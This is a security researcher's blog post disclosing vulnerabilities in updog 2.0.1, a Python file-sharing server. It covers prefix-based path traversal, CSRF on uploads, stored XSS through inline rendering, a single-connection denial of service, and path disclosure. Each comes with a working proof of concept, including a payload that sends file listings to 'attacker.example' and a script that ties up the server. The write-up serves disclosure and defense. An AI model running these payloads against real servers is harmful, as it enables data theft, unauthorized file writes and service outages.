---
title: "Exploring vulnerabilities in updog 2.0.1 (latest)"
date: 2026-12-13
description: "A walkthrough of the vulnerabilities I found in updog 2.0.1 - an unfixed path traversal from 2020, CSRF that bypasses password protection, stored XSS through inline file rendering, and a single-connection denial of service."
keywords:
  - updog
  - path traversal
  - csrf
  - stored xss
  - denial of service
  - file upload
  - werkzeug
  - flask
  - python security
  - bug hunting
---

## what is updog?
~~```not much, how about you?```~~



[updog](https://github.com/sc0tfree/updog) is a Python tool created to replace the `SimpleHTTPServer`. it gives you a nice web interface to browse and download/upload files from a directory. it also has some nice features like basic auth and SSL. it's been around for a while and it's quite popular in the hacking scene

you can simply install it with pip and run it:

```bash
$ pip install updog
$ updog -d /tmp/share -p 9090
```
this is a simple way to transfer stuff between places. 

this week i spent some time hunting for vulnerabilities in the latest version (2.0.1). the code is very simple, but there are some cool attack paths you can follow

---

## path traversal - reported back in 2020 and still unfixed lol

this one has been public for over six years and no one fixed it.
it first appeared in the second issue of the repo [issue #2](https://github.com/sc0tfree/updog/issues/2) and then again in march 2026 at [issue #72](https://github.com/sc0tfree/updog/issues/72). the first issue was closed but the fix was never applied

the bug is in how updog validates paths. both the directory listing and the upload endpoint use `os.path.commonprefix` to check whether a requested path is inside the served directory:

```python
def is_valid_upload_path(path, base_directory):
    if path == '':
        return False
    in_question = os.path.abspath(path)
    return os.path.commonprefix([base_directory, in_question]) == base_directory
```

the problem is that `os.path.commonprefix` does a **string-level comparison**, not a path-component comparison. so it doesn't care about directory boundaries. if your base directory is `/srv/share`, the path `/srv/share_private` passes the check because the string `/srv/share` is a prefix of `/srv/share_private`. you get it.

this means that anyone can read and write files in sibling directories that share the same name prefix as the served directory

### PoC

```bash 
$ updog -d /tmp/share -p 9090
```

```bash
# reading files from neighbor folders 
$ curl --path-as-is "http://127.0.0.1:9090/..%2fshare_private/secret.txt"
~some top secret information~

# writing to /srv/share_private
$ curl -F file=@payload.txt \
  --form-string "path=/srv/share/../share_private" \
  http://127.0.0.1:9090/upload
# 302 - file written to /srv/share_private/payload.txt
```

---

## CSRF on upload - bypassing password protection

updog lets you upload files to the server through a `POST /upload` endpoint. it's a standard multipart form. the problem is that this endpoint has zero CSRF protection. it has no token, no `Origin` check and no `Referer` validation. and because it's just a regular multipart POST, the browser treats it as a "simple" request so no CORS preflight kicks in

now here's why this matters: when you authenticate to an updog instance, your browser caches the basic auth credentials and sends them automatically on every subsequent request to that origin. including cross-origin form submissions. so if you're already logged in and you visit a malicious page, that page can submit a file upload to the server and your browser will happily send your credentials along. you don't need to click anything, just visiting the page is enough

this means the `--password` protection is basically useless against this

### PoC

the attacker hosts a page like this:

```html
<form id="f" method="post" action="http://TARGET:9090/upload"
      enctype="multipart/form-data">
  <input type="file" name="file" id="i">
  <input type="hidden" name="path" value="/tmp/share">
</form>
<script>
const dt = new DataTransfer();
dt.items.add(new File(["malicious content"], "evil.txt",
  { type: "text/plain" }));
document.getElementById("i").files = dt.files;
document.getElementById("f").submit();
</script>
```

the victim visits this page while already authenticated to updog. the file gets uploaded, no interaction needed

```bash
# confirming the server accepts cross-origin uploads
$ curl -s -o /dev/null -w '%{http_code}\n' \
  -H "Origin: https://evil.example" \
  -H "Referer: https://evil.example/x" \
  -F "file=@payload.txt;filename=evil.txt" \
  --form-string "path=/tmp/share" \
  http://TARGET:9090/upload
302
```

---

## stored XSS via inline file rendering

updog has a nice feature where by adding a `?view` parameter it serves files inline in the browser instead of forcing you to download them. when you request `GET /somefile.html?view`, it serves the file with `Content-Disposition: inline` and guesses the MIME type from the extension. eg: for `.html` it uses the `Content-Type: text/html`

now if you combine this with the CSRF above you get a pretty nice attack chain: use the CSRF to upload an HTML file with javascript through the victim's browser, then redirect them to view it with `?view`. the script executes on the updog origin where the browser has the cached basic auth credentials, so from there you can list files, read them, exfiltrate everything to your server


### PoC

the attacker page uploads an HTML file and then redirects the victim to it:

```html
<form id="f" method="post" action="http://TARGET:9090/upload"
      enctype="multipart/form-data">
  <input type="file" name="file" id="i">
  <input type="hidden" name="path" value="/tmp/share">
</form>
<script>
const dt = new DataTransfer();
dt.items.add(new File([
  `<script>
   fetch('/').then(r => r.text()).then(t =>
     navigator.sendBeacon('https://attacker.example/exfil', t));
   <\/script>`
], 'x.html', { type: 'text/html' }));
document.getElementById("i").files = dt.files;
document.getElementById("f").submit();
setTimeout(() => location = 'http://TARGET:9090/x.html?view', 1500);
</script>
```

the victim lands on `/x.html?view`, the browser renders it as HTML, and the script sends the directory listing to the attacker

```bash
# confirming inline HTML rendering
$ curl -D- "http://TARGET:9090/x.html?view" 2>&1 | grep Content
Content-Disposition: inline; filename=x.html
Content-Type: text/html; charset=utf-8
```

---

## single-thread denial of service

to serve its web view updog starts Werkzeug by using the `run_simple` function, without passing `threaded=True` (which allows multi threads):

```python
run_simple(args.bind, int(args.port), app, ssl_context=ssl_context)
```

Werkzeug defaults to `threaded=False`, so the server handles one connection at a time. a single client that opens a TCP connection and sends a partial HTTP request allows you to hold this server hostage for how long you want. 

also, this happens before any authentication, so `--password` doesn't help.

### PoC

```bash
# terminal 1: hold the connection open with an incomplete request
$ python3 -c "
import socket, time
s = socket.create_connection(('TARGET', 9090))
s.send(b'GET / HTTP/1.1\r\nHost: x\r\n')
time.sleep(600)
"

# terminal 2: try to reach updog
$ curl -m 5 http://TARGET:9090/
# hangs for 5 seconds, then times out

```
---

## path disclosure bypassing --hide-base-path

updog has a `--hide-base-path` option to prevent leaking the server's directory structure. but when a file or directory is unreadable, the error message includes the full absolute path:

```python
abort(403, 'Read Permission Denied: ' + requested_path)
```

so even with `--hide-base-path` enabled, an attacker can learn the full path just by requesting something unreadable. useful for crafting upload paths in the traversal bug

### PoC

```bash
# with --hide-base-path enabled, request an unreadable path
$ curl http://TARGET:9090/locked
# response: Read Permission Denied: /home/dummy/share/locked
```
---

## what about RCE?

here's a quick demo of reaching RCE on a misconfigured instance:

<video controls muted loop playsinline preload="metadata">
  <source src="/assets/videos/updog-rce-root.mp4" type="video/mp4">
  your browser does not support the video tag.
</video>

in the scenario above, if the operator runs `sudo updog -d /` (to bind a low port, for example), you can upload a cron job to `/etc/cron.d/` and the cron daemon picks it up automatically, giving you remote code execution.

this isn't really a vulnerability in updog. 

when the base directory is `/`, every path on the system is a valid upload target by design. it's just a misconfiguration that allows you to do bad things with it. especially if it's running as root.

other RCE paths exist but all require something else running on the host: SSH for planting `authorized_keys`, a PHP/Node server for a webshell, or the operator restarting updog after you've overwritten its template or launcher. none of these are vulnerabilities in updog itself

---

have a nice day! :)